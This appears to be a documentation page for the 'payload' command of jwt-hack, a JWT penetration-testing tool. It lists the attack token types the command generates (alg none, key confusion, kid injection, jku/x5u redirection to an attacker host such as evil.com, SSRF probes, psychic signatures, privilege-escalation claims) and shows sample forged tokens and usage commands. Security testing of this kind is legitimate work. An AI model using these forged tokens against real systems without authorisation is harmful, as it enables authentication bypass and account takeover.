+++
toc = true
title = "payload"
weight = 5
+++

Generate attack tokens from an existing JWT. You give it a token, it rewrites headers, claims, or signatures into the shapes that break common verification mistakes, and prints each as a ready-to-send token.

## Usage

```bash
jwt-hack payload <TOKEN> [OPTIONS]
```

With no `--target`, it runs every category (`--target=all`). Narrow it to one or several comma-separated targets to keep the output readable:

```bash
jwt-hack payload "$TOKEN" --target none
```

```text
▎ None Algorithm (none)
  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0In0

▎ None Algorithm (NonE)
  eyJhbGciOiJOb25FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0In0

▎ None Algorithm (NONE)
  eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0In0
```

## Options

| Flag | Default | Description |
|------|---------|-------------|
| `--target <TYPE>` | `all` | One or more targets, comma-separated. See the table below. |
| `--public-key <PEM\|PATH>` | none | Server public key, inline PEM or a file path. Used by `alg_confusion` to forge a fully signed HS token with the key bytes as the HMAC secret. |
| `--jwk-attack <DOMAIN>` | none | Attacker-controlled domain for `jku`/`x5u`. Required for those targets. |
| `--jwk-trust <DOMAIN>` | none | A trusted domain to fold into bypass variants (e.g. `trusted.com@evil.com`). |
| `--jwk-protocol <PROTO>` | `https` | Protocol for the generated `jku`/`x5u` URLs. |

## Targets

### Algorithm

| Target | What it does |
|--------|--------------|
| `none` | `alg` set to `none`/`NonE`/`NONE` with an empty signature: the classic signature strip. |
| `alg_confusion` | Downgrade RS/PS/ES/EdDSA to the matching HS family. With `--public-key`, forges a fully signed HS token (public key bytes as the secret, across common PEM byte-normalizations); without it, emits the unsigned downgrade header plus a `none` variant. |
| `alg_edge` | Missing, null, boolean, numeric, object, whitespace, case, and array `alg` values that stress loose header parsers. |
| `alg_family_swap` | Cross-family swap (PS<->RS, ES family) while keeping `kid` so the server still resolves the same key. |
| `none_sig` | `alg: none` but with a non-empty signature, for verifiers that only string-match the alg. |

### Key resolution (kid / jwk / x5c)

| Target | What it does |
|--------|--------------|
| `kid_sql` | SQL injection strings in `kid`. |
| `kid_traversal` | Unix, Windows, and URL-encoded path traversal in `kid`, including known-empty-file paths signed with empty bytes. |
| `kid_predictable` | Predictable key-file paths in `kid`. |
| `kid_wildcard` | Empty, null, and wildcard `kid` fallbacks, HS256-signed with an empty secret. |
| `kid_injection` | NoSQL (e.g. `{"$ne":null}`), OS command, SSTI, LDAP, and CRLF vectors in `kid`, emitted unsigned since the sink fires at key lookup. |
| `jwk_embed` | Embed an attacker RSA `jwk` in the header and sign with the matching private key. |
| `jwk_embed_ec` | Same, EC key, signed ES256. |
| `jwk_embed_oct` | Embed a generated symmetric `oct` JWK and sign with the matching key using HS256. |
| `x5c` | Inject a sample `x5c` certificate chain and malformed null, scalar, object, or element types. |
| `x5t` | Probe `x5t`/`x5t#S256` certificate-thumbprint key selection, including malformed and conflicting values. |
| `x5c_signed` | Self-signed cert in `x5c` with matching `x5t`/`x5t#S256` thumbprints and signature; verifiers that trust `x5c[0]` accept it. |

### URL / SSRF

| Target | What it does |
|--------|--------------|
| `jku` | Rewrite the `jku` header to attacker-controlled JWKS. Needs `--jwk-attack`; with `--jwk-trust`, also probes userinfo, CRLF, trusted-host prefix, and query-string allowlist mistakes. |
| `x5u` | Same, for the `x5u` certificate URL. Needs `--jwk-attack`; with `--jwk-trust`, also probes userinfo, CRLF, trusted-host prefix, and query-string allowlist mistakes. |
| `ssrf` | `jku`/`x5u` SSRF probe URLs for internal hosts and cloud metadata, including alternate numeric IPv4 and IPv4-mapped IPv6 loopback forms, without needing `--jwk-attack`. |

### Header tricks

| Target | What it does |
|--------|--------------|
| `cty` | `cty` content-type values aimed at XXE and deserialization sinks. |
| `crit` | Unknown, missing, empty, duplicated, and malformed `crit` entries that probe verifiers which mishandle the required string array. |
| `b64` | RFC 7797 `b64: false` variants, including raw-payload compact and Flattened JSON serializations signed over the unencoded claims bytes. |
| `zip` | `zip` compression variants plus a decompression-bomb probe. |
| `typ_confusion` | `typ` set to JWT, access-token, ID-token, and security-event media-type variants, plus malformed casing and suffixes. |
| `dup_key` | Duplicate JSON keys (`alg`/`typ`/`kid`/`crit`/`jku`/`x5u`) in the header, built as raw JSON so dedup does not collapse them. |
| `nested` | Nested JWT via `cty: JWT`. |
| `header_quirks` | BOM, whitespace, padded base64url segments, and trailing-junk variations. |
| `jws_json` | JWS Flattened and General JSON Serializations, including a multi-signature probe, instead of compact form. |

### Signature

| Target | What it does |
|--------|--------------|
| `empty_sig` | Strip the signature while keeping the original `alg`. |
| `psychic` | ECDSA all-zero "psychic" signature (CVE-2022-21449). |
| `sig_malleability` | ECDSA high-S (`s' = n - s`) for ES256/384/512 and ES256K, a DER-encoded signature, and structural probes (all-zero, truncated, trailing-byte-extended). |

### Claims (token body)

Emitted as `alg: none`, so they land once a signature bypass is in hand. Re-sign with [encode](/usage/commands/encode/) if you recover the key.

| Target | What it does |
|--------|--------------|
| `claims_privesc` | Privilege-escalation claims: `role`, `admin`, `scope`, `groups`, and JavaScript prototype-pollution keys such as `__proto__` and `constructor`. |
| `claims_exp` | `exp`/`nbf`/`iat` manipulation, including type juggling across null, boolean, array, and object values plus claim removal. |
| `claims_confusion` | `iss`/`aud`/`sub` confusion (array vs string, wildcards) plus duplicate `role`, `iss`, `aud`, and `sub` keys. |
| `claim_injection` | XSS, SQLi, SSTI, log4j JNDI, path traversal, and CRLF sprayed into string-valued claims, including nested objects and arrays. |

### JWE

| Target | What it does |
|--------|--------------|
| `jwe` | JWE key-management/content-encryption variants, malformed `enc` and ECDH ephemeral-key (`epk`) values, IV/tag length boundaries, and PBES2 iteration-count/type probes. For a CBC-encrypted JWE input, also emits ciphertext and IV mutations for padding-oracle checks; GCM inputs do not receive CBC mutations. Judge by the server's differential or latency response, not by successful decryption. |

## Examples

Point key resolution at an attacker JWKS, keeping a trusted host in the URL for filter bypasses:

```bash
jwt-hack payload "$TOKEN" --target jku,x5u --jwk-attack evil.com --jwk-trust trusted.com --jwk-protocol http
```

Forge a signed alg-confusion token once you have the server's RSA public key:

```bash
jwt-hack payload "$RSA_TOKEN" --target alg_confusion --public-key ./server-pub.pem
```

Dump everything to a file to feed an Intruder-style runner:

```bash
jwt-hack payload "$TOKEN" --target all > payloads.txt
```

## Notes

- An unknown `--target` returns an error listing the supported targets, including in JSON mode.
- `jku`/`x5u`/`ssrf` only produce output when relevant; `jku` and `x5u` need `--jwk-attack` or they are skipped with a warning.
- A five-segment JWE input must use `--target jwe`; JWS-only payload categories are not applicable to encrypted tokens.
